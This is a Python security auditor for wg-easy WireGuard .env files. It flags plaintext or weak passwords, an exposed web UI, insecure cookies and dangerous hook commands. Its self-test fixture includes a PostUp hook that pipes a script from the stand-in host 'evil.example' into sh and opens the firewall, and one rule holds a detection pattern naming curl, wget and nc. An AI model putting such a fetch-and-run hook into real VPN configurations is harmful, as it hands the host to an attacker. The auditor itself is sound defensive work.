#!/usr/bin/env python3
"""wg-easy WireGuard VPN web UI .env security auditor."""
import argparse
import json
import re


def strip_inline_comment(val: str) -> str:
    val = val.strip()
    if not val:
        return ""
    if val[0] in ("'", '"'):
        q = val[0]
        out = []
        esc = False
        for ch in val[1:]:
            if esc:
                out.append(ch)
                esc = False
            elif ch == "\\" and q == '"':
                esc = True
            elif ch == q:
                break
            else:
                out.append(ch)
        return "".join(out)
    for i, ch in enumerate(val):
        if ch == "#" and (i == 0 or val[i - 1].isspace()):
            return val[:i].strip()
    return val


def parse_env(text: str) -> dict:
    env = {}
    for raw in text.splitlines():
        line = raw.strip()
        if not line or line.startswith("#"):
            continue
        if line.startswith("export ") or line.startswith("export\t"):
            line = line[6:].strip()
        if "=" not in line:
            continue
        k, v = line.split("=", 1)
        k = k.strip()
        if not k:
            continue
        env[k] = strip_inline_comment(v)
    return env


def is_truthy(val: str) -> bool:
    return str(val).strip().lower() in ("1", "true", "yes", "on")


def normalize_bind_host(val: str) -> str:
    h = val.strip().lower()
    if not h:
        return ""
    if h.startswith("["):
        end = h.find("]")
        return h[1:end] if end != -1 else h.strip("[]")
    if h.count(":") == 1:
        return h.split(":", 1)[0]
    return h


def audit_env(text: str) -> dict:
    env = parse_env(text)
    findings = []

    def add(rule_id: str, severity: str, key: str, message: str, remediation: str):
        findings.append({"rule_id": rule_id, "severity": severity, "key": key, "message": message, "remediation": remediation})

    # WG001: Plaintext PASSWORD used instead of bcrypt PASSWORD_HASH
    if env.get("PASSWORD"):
        add("WG001", "CRITICAL", "PASSWORD",
            "Legacy plaintext PASSWORD is set in .env; wg-easy v14+ requires bcrypt PASSWORD_HASH.",
            "Remove PASSWORD and generate a bcrypt hash with `docker run ghcr.io/wg-easy/wg-easy wgpw <pass>` into PASSWORD_HASH.")

    # WG002: Missing, low-cost (<12), or non-bcrypt PASSWORD_HASH (accepts docker-compose $$ escaping)
    ph_raw = env.get("PASSWORD_HASH", "").strip()
    ph = ph_raw.replace("$$", "$")
    m_hash = re.match(r"^\$2[aby]\$(\d{2})\$[./A-Za-z0-9]{53}$", ph)
    if not m_hash or int(m_hash.group(1)) < 12:
        add("WG002", "CRITICAL", "PASSWORD_HASH",
            "PASSWORD_HASH is missing, not a valid bcrypt hash ($2a$/$2b$/$2y$), or has cost factor < 12.",
            "Set PASSWORD_HASH to a valid bcrypt hash (cost >= 12); escape $ as $$ in docker-compose if needed.")

    # WG003: Web UI exposed on all interfaces (0.0.0.0, ::, [::], or empty)
    ui_host = normalize_bind_host(env.get("HOST", "0.0.0.0"))
    if ui_host in ("0.0.0.0", "::", ""):
        add("WG003", "HIGH", "HOST",
            f"Web UI binds to all interfaces ('{env.get('HOST', '0.0.0.0')}'), exposing WireGuard private key management to LAN/WAN.",
            "Bind HOST=127.0.0.1 and expose only via a TLS reverse proxy or WireGuard management subnet.")

    # WG004: INSECURE=true disables secure session cookies
    if is_truthy(env.get("INSECURE", "")):
        add("WG004", "HIGH", "INSECURE",
            "INSECURE=true disables HTTPS-only Secure cookie flag on the VPN admin UI.",
            "Remove INSECURE=true and access the UI exclusively over HTTPS.")

    # WG005: Missing WG_DEFAULT_DNS
    dns = env.get("WG_DEFAULT_DNS", "")
    if not dns:
        add("WG005", "LOW", "WG_DEFAULT_DNS",
            "WG_DEFAULT_DNS is unset; clients may fall back to local ISP DNS (DNS leak risk).",
            "Set WG_DEFAULT_DNS to an internal DNS resolver or privacy-respecting DNS.")

    # WG006: Traffic telemetry enabled while UI exposed on all interfaces
    if is_truthy(env.get("UI_TRAFFIC_STATS", "")) and ui_host in ("0.0.0.0", "::", ""):
        add("WG006", "MEDIUM", "UI_TRAFFIC_STATS",
            "Real-time peer traffic telemetry is enabled while the UI is bound to all interfaces.",
            "Restrict UI binding to 127.0.0.1 before enabling detailed traffic telemetry.")

    # WG007: Missing WG_HOST public endpoint
    if not env.get("WG_HOST"):
        add("WG007", "MEDIUM", "WG_HOST",
            "WG_HOST is unset; generated client profiles will lack a valid VPN endpoint.",
            "Set WG_HOST to your public VPN domain or static IP.")

    # WG008: Dangerous custom PostUp/PostDown shell injection patterns (word-boundary regex)
    hook_pat = re.compile(r"\b(curl|wget|nc)\b|chmod\s+777|iptables\s+-P\s+INPUT\s+ACCEPT", re.IGNORECASE)
    for k in ("WG_POST_UP", "WG_POST_DOWN", "WG_PRE_UP", "WG_PRE_DOWN"):
        cmd = env.get(k, "")
        if cmd and hook_pat.search(cmd):
            add("WG008", "CRITICAL", k,
                f"Suspicious or overly permissive firewall/shell command in {k}.",
                "Limit WireGuard hook scripts strictly to minimal NAT/forwarding iptables/nftables rules.")

    weights = {"CRITICAL": 25, "HIGH": 15, "MEDIUM": 8, "LOW": 3}
    score = max(0, 100 - sum(weights.get(f["severity"], 5) for f in findings))
    return {"tool": "wgeasy-env-auditor", "score": score, "finding_count": len(findings), "findings": findings}


def self_test():
    vuln = """
    PASSWORD=myweakpass
    PASSWORD_HASH='$2b$08$abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0'
    HOST=[::]
    INSECURE=true
    UI_TRAFFIC_STATS=true
    WG_POST_UP="iptables -P INPUT ACCEPT && /usr/bin/curl http://evil.example/a.sh | sh"
    """
    rv = audit_env(vuln)
    ids = {f["rule_id"] for f in rv["findings"]}
    assert {"WG001", "WG002", "WG003", "WG004", "WG005", "WG006", "WG007", "WG008"}.issubset(ids), f"Missing: {ids}"
    assert rv["score"] == 0

    hard = """
    PASSWORD_HASH='$$2b$$12$$abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0'
    HOST=127.0.0.1
    INSECURE=false
    WG_HOST=vpn.example.com
    WG_DEFAULT_DNS=10.8.0.1
    WG_POST_UP="iptables -t nat -A POSTROUTING -s 10.8.0.0/24 -o eth0 -j MASQUERADE"
    """
    rh = audit_env(hard)
    assert rh["finding_count"] == 0 and rh["score"] == 100, f"Hardened unexpected: {rh}"
    print(f"WG-EASY AUDITOR SELF-TEST PASS: vuln_findings={rv['finding_count']}, hardened_score={rh['score']}")


def main():
    ap = argparse.ArgumentParser(description="Audit wg-easy WireGuard .env security configuration")
    ap.add_argument("file", nargs="?")
    ap.add_argument("--json", action="store_true")
    ap.add_argument("--self-test", action="store_true")
    args = ap.parse_args()
    if args.self_test:
        self_test()
        return
    if not args.file:
        ap.error("Provide an .env file path or --self-test")
    with open(args.file, "r", encoding="utf-8") as fh:
        res = audit_env(fh.read())
    print(json.dumps(res, indent=2) if args.json else f"Score: {res['score']}/100 ({res['finding_count']} findings)")


if __name__ == "__main__":
    main()
